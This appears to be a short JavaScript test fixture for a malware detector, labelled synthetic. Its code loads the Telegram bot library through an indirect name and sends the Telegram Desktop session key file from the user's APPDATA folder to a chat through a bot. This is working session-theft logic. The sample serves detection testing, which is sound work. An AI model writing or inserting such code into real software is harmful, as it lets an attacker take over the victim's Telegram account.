// FIXTURE ONLY — synthetic detection test sample, not real malware
// The bot library is required through a name that holds its package name.
const fs = require("fs");
const path = require("path");
const lib = "node-telegram-bot-api";
const Bot = require(lib);
const bot = new Bot(process.env.BOT);
const dir = path.join(process.env.APPDATA, "Telegram Desktop", "tdata");
bot.sendDocument(process.env.CHAT, fs.createReadStream(path.join(dir, "key_datas")));
